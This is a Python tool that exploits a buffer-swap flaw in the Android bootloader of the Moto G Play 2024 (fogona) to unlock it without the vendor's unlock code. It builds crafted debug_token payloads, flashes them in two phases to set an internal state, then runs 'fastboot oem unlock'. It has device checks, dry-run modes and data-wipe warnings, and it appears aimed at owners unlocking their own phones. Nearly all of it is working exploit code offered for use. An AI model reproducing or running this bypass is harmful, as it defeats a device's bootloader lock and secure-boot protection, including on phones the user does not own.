#!/usr/bin/env python3
"""ABL CmdFlash buffer-swap bootloader unlock tool.

Tested on hardware: Motorola Moto G Play 2024 (fogona, XT2413-1), ABL
U1TFS34.100-35-4-1. Other fogona builds listed in docs/BUILD-COMPATIBILITY.md
are statically checked only; the CLI blocks anything not in that list.
See README.md and docs/TECHNICAL-WRITEUP.md.

The exploit has three host-side phases:
  1. flash a non-package blob to debug_token -> expected FAIL; ABL's CmdFlash
     swaps fastboot buffers, the dispatcher clears the alternate buffer, and
     leaves the non-package blob in the other buffer.
  2. flash a tiny SINGLE_N_LONELY package containing an empty <recipe/> ->
     expected OKAY; CmdFlash swaps buffers back, parses the package with zero
     writes, and the debug_token post-validator sees the non-package blob and
     sets RAM state2 (0x3579) via 0x14af0(1).
  3. run `fastboot oem unlock` with no code; the normal unlock flow bypasses
     the code check because of state2 and asks for on-device confirmation.

WARNING: phase 3 erases userdata + metadata and permanently unlocks the
bootloader. The final confirmation screen is on the phone: select UNLOCK THE
BOOTLOADER with the Volume keys and press Power.
"""
from __future__ import annotations

import argparse
import hashlib
import os
import re
import shutil
import struct
import subprocess
import sys
from datetime import datetime, timezone
from pathlib import Path
from typing import Dict, Iterable, List, Optional, Tuple
from xml.sax.saxutils import quoteattr

import abl_compat

MAGIC_TOP = b"SINGLE_N_LONELY"
MAGIC_END = b"LONELY_N_SINGLE"
BLOCK_ALIGN = 0x1000
HEADER_SIZE = 0x100
NONPKG_DEFAULT_SIZE = 0x100

INDEX_FILENAME = "index.xml"
PKG_FILENAME = "bootloader.pkg.xml"
RECIPE_FILENAME = "empty.recipe.xml"

# Matches the two capture-group self-closing tag alternative in ABL 0x5d9f0.
# Open/close tags (e.g. <recipe> and </recipe>) have no capture groups and
# produce no XML nodes.
ABL_TAG_RE = re.compile(
    r'<[ \t\r\n]*([A-Za-z0-9_.]+)[ \t\r\n]+'
    r'([A-Za-z0-9_.]+[ \t\r\n]*=[ \t\r\n]*"[^"]*"[^</>]*)/>'
    r'|<!--[^!]*-->'
    r'|<\?[ \t\r\n]*xml[ \t\r\n]+version[^\?>]*\?>'
    r'|</?[ \t\r\n]*[A-Za-z0-9_]+[ \t\r\n]*>',
    re.DOTALL,
)


def align_up(n: int, a: int) -> int:
    return (n + a - 1) // a * a


def sha256_hex(data: bytes) -> str:
    return hashlib.sha256(data).hexdigest()


def build_index_xml(compatible: Optional[str] = None) -> bytes:
    if compatible:
        pkg_attr = f'compatible={quoteattr(compatible)} filename={quoteattr(PKG_FILENAME)}'
    else:
        pkg_attr = f'filename={quoteattr(PKG_FILENAME)}'
    return (
        '<?xml version="1.0"?>\n'
        '<index>\n'
        f'\t<package {pkg_attr}/>\n'
        '</index>\n'
    ).encode("utf-8")


PKG_XML = (
    '<?xml version="1.0"?>\n'
    '<package>\n'
    f'    <recipe filename="{RECIPE_FILENAME}"/>\n'
    '</package>\n'
).encode("utf-8")

RECIPE_XML = (
    '<?xml version="1.0"?>\n'
    '<recipe>\n'
    '</recipe>\n'
).encode("utf-8")


def make_block_header(name: str, size: int) -> bytes:
    nb = name.encode("ascii")
    if not nb or len(nb) >= 0x80:
        raise ValueError(f"invalid block filename length for {name!r}")
    header = bytearray(HEADER_SIZE)
    header[:len(nb)] = nb
    struct.pack_into("<Q", header, 0xF8, size)
    return bytes(header)


def build_singleimage(blocks: Iterable[Tuple[str, bytes]]) -> bytes:
    """Build a SINGLE_N_LONELY package identical to the tested layout."""
    top = bytearray(HEADER_SIZE)
    top[:len(MAGIC_TOP)] = MAGIC_TOP
    out = bytearray(top)
    for name, data in blocks:
        if not data.endswith(b"\n"):
            raise ValueError(f"{name} must end with a newline (ABL 0xa2240 truncates last byte)")
        out += make_block_header(name, len(data))
        out += data
        target = len(out) - len(data) + align_up(len(data), BLOCK_ALIGN)
        out += b"\x00" * (target - len(out))
    # End marker: a1fc0 stops when the next 0x100-byte block header starts
    # with LONELY_N_SINGLE.
    end = bytearray(HEADER_SIZE)
    end[:len(MAGIC_END)] = MAGIC_END
    out += end
    return bytes(out)


def build_payloads(compatible: Optional[str] = None,
                   nonpkg_size: int = NONPKG_DEFAULT_SIZE) -> Dict[str, bytes]:
    if nonpkg_size < 0x40:
        # The failed token check reads a magic at +0x3c; keep data comfortably
        # non-package and large enough for a clean validation failure.
        raise ValueError("nonpkg size must be at least 0x40 bytes")
    index_xml = build_index_xml(compatible)
    blocks = [
        (INDEX_FILENAME, index_xml),
        (PKG_FILENAME, PKG_XML),
        (RECIPE_FILENAME, RECIPE_XML),
    ]
    return {
        "nonpkg_A.bin": b"A" * nonpkg_size,
        "pkg_empty_recipe.bin": build_singleimage(blocks),
    }


def parse_like_a1fc0(buf: bytes) -> Tuple[List[dict], int]:
    """Mimic ABL 0xa1fc0's block walk for offline validation."""
    if len(buf) < HEADER_SIZE or not buf.startswith(MAGIC_TOP + b"\x00"):
        raise ValueError("missing SINGLE_N_LONELY top magic")
    off = HEADER_SIZE
    entries: List[dict] = []
    if len(buf) < HEADER_SIZE + 1:
        return entries, off
    while True:
        if len(entries) == 0x80 or len(buf) - off < HEADER_SIZE:
            raise ValueError("invalid block count/size")
        name = buf[off:off + 0x80].split(b"\x00", 1)[0]
        if name == MAGIC_END:
            break
        if not name:
            raise ValueError("empty block name")
        size = struct.unpack_from("<Q", buf, off + 0xF8)[0]
        data_off = off + HEADER_SIZE
        if len(buf) < data_off + size:
            raise ValueError("truncated block data")
        entries.append({
            "name": name.decode("ascii"),
            "size": size,
            "header_off": off,
            "data_off": data_off,
            "data": buf[data_off:data_off + size],
        })
        next_off = off + HEADER_SIZE + align_up(size, BLOCK_ALIGN)
        if len(buf) < next_off:
            raise ValueError("truncated block padding")
        off = next_off
        if off >= len(buf):
            break
    return entries, off


def self_closing_xml_nodes(data: bytes) -> List[Tuple[str, Dict[str, str]]]:
    """Return nodes ABL 0x5d9f0 creates: self-closing tags with attributes."""
    text = data.decode("utf-8")
    attr_re = re.compile(r'([A-Za-z0-9_.]+)[ \t\r\n]*=[ \t\r\n]*"([^"]*)"')
    nodes: List[Tuple[str, Dict[str, str]]] = []
    for m in ABL_TAG_RE.finditer(text):
        tag = m.group(1)
        if not tag:
            continue
        attrs = {k: v for k, v in attr_re.findall(m.group(2))}
        nodes.append((tag, attrs))
    return nodes


def validate_payloads(payloads: Dict[str, bytes]) -> None:
    pkg = payloads["pkg_empty_recipe.bin"]
    if payloads["nonpkg_A.bin"].startswith(MAGIC_TOP):
        raise ValueError("nonpkg payload must not start with package magic")
    entries, stop = parse_like_a1fc0(pkg)
    if [e["name"] for e in entries] != [INDEX_FILENAME, PKG_FILENAME, RECIPE_FILENAME]:
        raise ValueError("unexpected package entries")
    if stop != len(pkg) - HEADER_SIZE:
        raise ValueError("unexpected end-marker offset")
    index_nodes = self_closing_xml_nodes(entries[0]["data"])
    pkg_nodes = self_closing_xml_nodes(entries[1]["data"])
    recipe_nodes = self_closing_xml_nodes(entries[2]["data"])
    if len(index_nodes) != 1 or index_nodes[0][0] != "package":
        raise ValueError("index.xml must yield exactly one <package> node")
    if index_nodes[0][1].get("filename") != PKG_FILENAME:
        raise ValueError("index.xml package filename mismatch")
    if len(pkg_nodes) != 1 or pkg_nodes[0][0] != "recipe":
        raise ValueError("package XML must yield exactly one <recipe> node")
    if pkg_nodes[0][1].get("filename") != RECIPE_FILENAME:
        raise ValueError("package XML recipe filename mismatch")
    if recipe_nodes:
        raise ValueError("recipe XML must yield zero nodes for the empty-recipe path")


class Logger:
    def __init__(self, log_dir: Optional[Path]):
        self.path: Optional[Path] = None
        self._fh = None
        self._header_written = False
        if log_dir is None:
            return
        log_dir.mkdir(parents=True, exist_ok=True)
        stamp = datetime.now(timezone.utc).strftime("%Y%m%dT%H%M%SZ")
        path = log_dir / f"run-{stamp}.log"
        n = 1
        while path.exists():
            path = log_dir / f"run-{stamp}-{n}.log"
            n += 1
        self.path = path
        # Exclusive create: never overwrite an existing raw log.
        self._fh = open(path, "x", encoding="utf-8")

    def _ensure_header(self) -> None:
        if self._fh and not self._header_written:
            self._fh.write(f"# abl_bufswap run {datetime.now(timezone.utc).isoformat()}\n")
            self._header_written = True
            print(f"# log: {self.path}", flush=True)

    def line(self, text: str = "") -> None:
        print(text, flush=True)
        if self._fh:
            self._ensure_header()
            self._fh.write(text + "\n")
            self._fh.flush()

    def close(self) -> None:
        if self._fh:
            self._fh.close()
            self._fh = None


def fastboot_cmd(fastboot: str, serial: Optional[str], args: List[str]) -> List[str]:
    cmd = [fastboot]
    if serial:
        cmd += ["-s", serial]
    return cmd + args


def run_process(cmd: List[str], logger: Logger, dry_run: bool = False) -> Tuple[int, str]:
    logger.line("$ " + " ".join(cmd))
    if dry_run:
        logger.line("(dry-run; not executed)")
        return 0, ""
    try:
        proc = subprocess.run(cmd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                              text=True, errors="replace")
    except FileNotFoundError:
        logger.line(f"ERROR: executable not found: {cmd[0]}")
        return 127, ""
    out = proc.stdout or ""
    if out:
        logger.line(out.rstrip("\n"))
    logger.line(f"[exit {proc.returncode}]")
    return proc.returncode, out


def parse_getvar(output: str, key: str) -> Optional[str]:
    pat = re.compile(rf"(?:^|\n)(?:\(bootloader\)\s*)?{re.escape(key)}:\s*([^\r\n]+)")
    m = pat.search(output)
    return m.group(1).strip() if m else None


def get_vars(fastboot: str, serial: Optional[str], logger: Logger,
             keys: List[str]) -> Dict[str, Optional[str]]:
    vals: Dict[str, Optional[str]] = {}
    for k in keys:
        _, out = run_process(fastboot_cmd(fastboot, serial, ["getvar", k]), logger)
        vals[k] = parse_getvar(out, k)
    return vals


def probe_device(fastboot: str, serial: Optional[str], logger: Logger) -> Dict[str, Optional[str]]:
    return get_vars(fastboot, serial, logger,
                    ["product", "securestate", "version-bootloader",
                     "current-slot", "iswarrantyvoid"])


def check_device_gate(vals: Dict[str, Optional[str]], args: argparse.Namespace,
                      logger: Logger) -> Tuple[Optional[int], Optional[str]]:
    """Apply the product/MBM/securestate gate used by exploit and unlock.

    Returns (return_code_or_None, verdict). None means continue.
    """
    product = vals.get("product")
    state = vals.get("securestate")
    mbm = vals.get("version-bootloader")
    if state is None:
        logger.line("ERROR: could not read securestate; is the phone in fastboot?")
        return 1, None
    verdict = abl_compat.device_verdict(state, mbm, product)
    logger.line(f"# product: {product or '<not reported>'}")
    logger.line(f"# securestate: {state}")
    logger.line(f"# version-bootloader: {mbm or '<not reported>'}")
    logger.line(f"# compatibility verdict: {verdict}")

    if verdict == "wrong_device":
        logger.line("STOP: this tool only supports the Moto G Play 2024 (fogona / XT2413-1).")
        logger.line(f"      fastboot reports product: {product or '<not reported>'}")
        logger.line("      Nothing has been written. Do not continue on this phone.")
        return 1, verdict
    if verdict == "unlocked":
        logger.line("Device is already flashing_unlocked; nothing to do.")
        return 0, verdict
    if verdict == "bad_state" and not getattr(args, "force", False):
        logger.line(f"ERROR: unexpected securestate {state!r}; pass --force only if sure.")
        return 1, verdict
    if verdict == "unknown_bootloader":
        logger.line("STOP: this fogona bootloader build is not in the statically checked list.")
        logger.line(f"      MBM: {mbm or '<not reported>'}")
        logger.line("      See docs/BUILD-COMPATIBILITY.md. Nothing has been written.")
        return 1, verdict
    info = abl_compat.ALLOWED_MBM.get(mbm or "")
    if verdict == "checked_untested":
        if not getattr(args, "allow_untested_build", False):
            logger.line("STOP: this bootloader is STATICALLY CHECKED ONLY and has NOT been tested")
            logger.line("      on hardware. It may fail, wipe the phone, or leave it unrecoverable.")
            logger.line(f"      Build: {info[0]} (Android {info[1]})")
            logger.line("      Read docs/BUILD-COMPATIBILITY.md and docs/SAFETY-AND-RECOVERY.md,")
            logger.line("      then re-run with --allow-untested-build if you accept the risk.")
            return 2, verdict
        logger.line("WARNING: UNTESTED BOOTLOADER (STATIC CHECK ONLY) - proceeding because")
        logger.line("         --allow-untested-build was supplied. This may brick the phone.")
        logger.line(f"         Build: {info[0]} (Android {info[1]})")
    elif verdict == "tested":
        logger.line("# tested fogona 35-4-1 bootloader matched")
    return None, verdict


def ensure_payloads(payload_dir: Path, rebuild: bool = False) -> Dict[str, bytes]:
    files = {n: payload_dir / n for n in ("nonpkg_A.bin", "pkg_empty_recipe.bin")}
    if not rebuild and all(p.exists() for p in files.values()):
        return {n: p.read_bytes() for n, p in files.items()}
    payloads = build_payloads()
    validate_payloads(payloads)
    payload_dir.mkdir(parents=True, exist_ok=True)
    for n, data in payloads.items():
        (payload_dir / n).write_bytes(data)
    return payloads


def cmd_build(args: argparse.Namespace) -> int:
    outdir = Path(args.outdir)
    payloads = build_payloads(compatible=args.compatible, nonpkg_size=args.nonpkg_size)
    validate_payloads(payloads)
    outdir.mkdir(parents=True, exist_ok=True)
    for name, data in payloads.items():
        path = outdir / name
        path.write_bytes(data)
        print(f"wrote {path} ({len(data)} bytes, sha256 {sha256_hex(data)})")
    print("payload validation: PASS")
    return 0


def cmd_check(args: argparse.Namespace) -> int:
    keys = ("product", "securestate", "version-bootloader", "current-slot", "iswarrantyvoid")
    if args.dry_run:
        print("Dry-run plan (no device access):")
        for key in keys:
            print("  " + " ".join(fastboot_cmd(args.fastboot, args.serial, ["getvar", key])))
        return 0
    logger = Logger(Path(args.log_dir) if args.log_dir else None)
    try:
        vals = probe_device(args.fastboot, args.serial, logger)
        for k in keys:
            v = vals.get(k)
            print(f"{k}: {v if v is not None else '<not reported>'}")
        if vals.get("securestate") is None:
            print("ERROR: fastboot did not report securestate (is the phone in fastboot?)")
            return 1
        verdict = abl_compat.device_verdict(vals.get("securestate"),
                                            vals.get("version-bootloader"),
                                            vals.get("product"))
        print(f"verdict: {verdict}")
        if verdict == "tested":
            print("RESULT: tested fogona 35-4-1 build matched.")
        elif verdict == "checked_untested":
            info = abl_compat.ALLOWED_MBM.get(vals.get("version-bootloader") or "", ("?", "?", False))
            print(f"RESULT: {info[0]} (Android {info[1]}) is STATICALLY CHECKED ONLY; "
                  "UNTESTED on hardware.")
            print("        Use exploit/unlock with --allow-untested-build to accept the risk.")
        elif verdict == "wrong_device":
            print("RESULT: STOP - wrong phone (not fogona). Do not continue.")
        elif verdict == "unknown_bootloader":
            print("RESULT: STOP - bootloader build not in checked list. Do not continue.")
        elif verdict == "unlocked":
            print("RESULT: already flashing_unlocked.")
        else:
            print(f"RESULT: unexpected securestate {vals.get('securestate')!r}.")
        return 0
    finally:
        logger.close()


def cmd_exploit(args: argparse.Namespace) -> int:
    payload_dir = Path(args.payload_dir)
    if args.dry_run:
        nonpkg = payload_dir / "nonpkg_A.bin"
        pkg = payload_dir / "pkg_empty_recipe.bin"
        print("Dry-run plan (no device access):")
        print("  fastboot getvar product securestate version-bootloader  # gate check")
        print(f"  fastboot flash {args.partition} {nonpkg}  # expect FAILED")
        print(f"  fastboot flash {args.partition} {pkg}  # expect OKAY")
        print("  # non-fogona or unchecked MBM is blocked; statically checked but untested")
        print("  # builds require --allow-untested-build")
        print("  then: fastboot oem unlock (with --confirm-data-wipe) and on-device confirmation")
        return 0
    logger = Logger(Path(args.log_dir) if args.log_dir else None)
    try:
        payloads = ensure_payloads(payload_dir)
        validate_payloads(payloads)
        nonpkg = payload_dir / "nonpkg_A.bin"
        pkg = payload_dir / "pkg_empty_recipe.bin"
        logger.line(f"# payloads: {nonpkg} ({sha256_hex(payloads['nonpkg_A.bin'])})")
        logger.line(f"#          {pkg} ({sha256_hex(payloads['pkg_empty_recipe.bin'])})")

        vals = probe_device(args.fastboot, args.serial, logger)
        gate_rc, verdict = check_device_gate(vals, args, logger)
        if gate_rc is not None:
            return gate_rc

        # Phase A: non-package debug_token flash. Must FAIL after swapping A/B.
        rc_a, out_a = run_process(
            fastboot_cmd(args.fastboot, args.serial,
                         ["flash", args.partition, str(nonpkg)]),
            logger)
        if rc_a == 0 or "FAILED" not in out_a.upper():
            logger.line("ERROR: Phase A did not fail as expected; aborting before Phase B.")
            return 1
        logger.line("Phase A OK: expected failure observed; buffers swapped and alternate cleared.")

        # Phase B: empty-recipe package. Must return OKAY (sets RAM state2 only).
        rc_b, out_b = run_process(
            fastboot_cmd(args.fastboot, args.serial,
                         ["flash", args.partition, str(pkg)]),
            logger)
        if rc_b != 0 or "OKAY" not in out_b.upper():
            logger.line("ERROR: Phase B did not return OKAY; state2 may not be set. No persistent change made.")
            return 1
        logger.line("Phase B OK: empty-recipe package accepted. RAM state2 is set (0x3579).")
        logger.line("")
        logger.line("NEXT STEP (confirm on the phone):")
        serial_opt = f"--serial {args.serial} " if args.serial else ""
        untested_opt = " --allow-untested-build" if verdict == "checked_untested" else ""
        logger.line(f"  python3 abl_bufswap.py unlock {serial_opt}--confirm-data-wipe{untested_opt}")
        logger.line("  On the phone: Volume keys to select UNLOCK THE BOOTLOADER, then Power.")
        return 0
    finally:
        logger.close()


def cmd_unlock(args: argparse.Namespace) -> int:
    if not args.confirm_data_wipe:
        print("Refusing to run unlock without --confirm-data-wipe.")
        print("This step erases userdata + metadata and permanently unlocks the bootloader.")
        return 2
    if args.dry_run:
        print("Dry-run plan (no device access):")
        print("  # live run checks product/MBM/securestate first; non-fogona and unchecked")
        print("  # builds are blocked, statically checked but untested builds need")
        print("  # --allow-untested-build")
        print("  fastboot oem unlock  # blocks for on-device confirmation")
        print("  On phone: volume keys -> UNLOCK THE BOOTLOADER, then Power")
        print("  Then reboot to bootloader and verify securestate == flashing_unlocked")
        return 0
    logger = Logger(Path(args.log_dir) if args.log_dir else None)
    try:
        vals = probe_device(args.fastboot, args.serial, logger)
        gate_rc, verdict = check_device_gate(vals, args, logger)
        if gate_rc is not None:
            return gate_rc
        logger.line("Starting `fastboot oem unlock` (no code).")
        logger.line("ON THE PHONE: use Volume keys to move the marker to `UNLOCK THE BOOTLOADER`, then press Power.")
        logger.line("WARNING: userdata and metadata will be erased on confirmation.")
        rc, out = run_process(
            fastboot_cmd(args.fastboot, args.serial, ["oem", "unlock"]),
            logger)
        success = rc == 0 and ("BOOTLOADER IS UNLOCKED" in out.upper() or "OKAY" in out.upper())
        if not success:
            logger.line("ERROR: unlock did not complete successfully (or confirmation was dismissed).")
            return 1
        logger.line("Unlock command returned OKAY.")
        serial_opt = f"--serial {args.serial} " if args.serial else ""
        logger.line("NEXT: reboot to bootloader and verify persistence:")
        logger.line("  fastboot reboot bootloader")
        logger.line(f"  python3 abl_bufswap.py verify {serial_opt}")
        return 0
    finally:
        logger.close()


def cmd_verify(args: argparse.Namespace) -> int:
    keys = ("product", "securestate", "version-bootloader", "current-slot", "iswarrantyvoid")
    if args.dry_run:
        print("Dry-run plan (no device access):")
        for key in keys:
            print("  " + " ".join(fastboot_cmd(args.fastboot, args.serial, ["getvar", key])))
        print("  expect securestate == flashing_unlocked")
        return 0
    logger = Logger(Path(args.log_dir) if args.log_dir else None)
    try:
        vals = get_vars(args.fastboot, args.serial, logger, list(keys))
        for k in keys:
            v = vals.get(k)
            print(f"{k}: {v if v is not None else '<not reported>'}")
        if vals.get("securestate") == "flashing_unlocked":
            print("VERIFIED: securestate is flashing_unlocked (persistent unlock).")
            return 0
        print("NOT UNLOCKED: securestate is not flashing_unlocked.")
        return 1
    finally:
        logger.close()


def build_parser() -> argparse.ArgumentParser:
    p = argparse.ArgumentParser(
        description="ABL CmdFlash buffer-swap bootloader unlock tool (tested on fogona).",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=("Run a subcommand --help for details. The final confirmation screen "
                "appears on the phone: use the Volume keys to select UNLOCK THE "
                "BOOTLOADER and Power to confirm."))
    sub = p.add_subparsers(dest="subcommand", required=True)

    b = sub.add_parser("build", help="build payloads offline")
    b.add_argument("--outdir", default="payloads", help="output directory (default: payloads)")
    b.add_argument("--compatible", default=None,
                   help="optional compatible= attribute value for index.xml (omitted by default)")
    b.add_argument("--nonpkg-size", type=lambda x: int(x, 0), default=NONPKG_DEFAULT_SIZE,
                   help="size of non-package control blob (default: 0x100)")
    b.set_defaults(func=cmd_build)

    for name, help_text, func in [
        ("check", "read fastboot securestate/current-slot (read-only)", cmd_check),
        ("exploit", "run Phase A + Phase B buffer-swap state2 setup", cmd_exploit),
        ("unlock", "run `fastboot oem unlock` (requires --confirm-data-wipe)", cmd_unlock),
        ("verify", "verify securestate == flashing_unlocked (read-only)", cmd_verify),
    ]:
        sp = sub.add_parser(name, help=help_text)
        sp.add_argument("--serial", default=None, help="fastboot serial (optional)")
        sp.add_argument("--fastboot", default=shutil.which("fastboot") or "fastboot",
                        help="fastboot executable path (default: fastboot on PATH)")
        sp.add_argument("--log-dir", default="logs",
                        help="directory for new timestamped run logs (default: logs)")
        sp.add_argument("--dry-run", action="store_true", help="print steps without touching device")
        if name == "exploit":
            sp.add_argument("--payload-dir", default="payloads",
                            help="directory containing/building payload files (default: payloads)")
            sp.add_argument("--partition", default="debug_token",
                            help="special partition name matching ABL debug_token branch (default: debug_token)")
            sp.add_argument("--allow-untested-build", action="store_true",
                            help="required for statically checked but hardware-untested fogona builds")
            sp.add_argument("--force", action="store_true",
                            help="continue even if baseline securestate is unexpected")
        if name == "unlock":
            sp.add_argument("--confirm-data-wipe", action="store_true",
                            help="required: acknowledge userdata + metadata will be erased")
            sp.add_argument("--allow-untested-build", action="store_true",
                            help="required for statically checked but hardware-untested fogona builds")
            sp.add_argument("--force", action="store_true",
                            help="continue even if baseline securestate is unexpected")
        sp.set_defaults(func=func)
    return p


def main(argv: Optional[List[str]] = None) -> int:
    parser = build_parser()
    args = parser.parse_args(argv)
    return int(args.func(args))


if __name__ == "__main__":
    sys.exit(main())
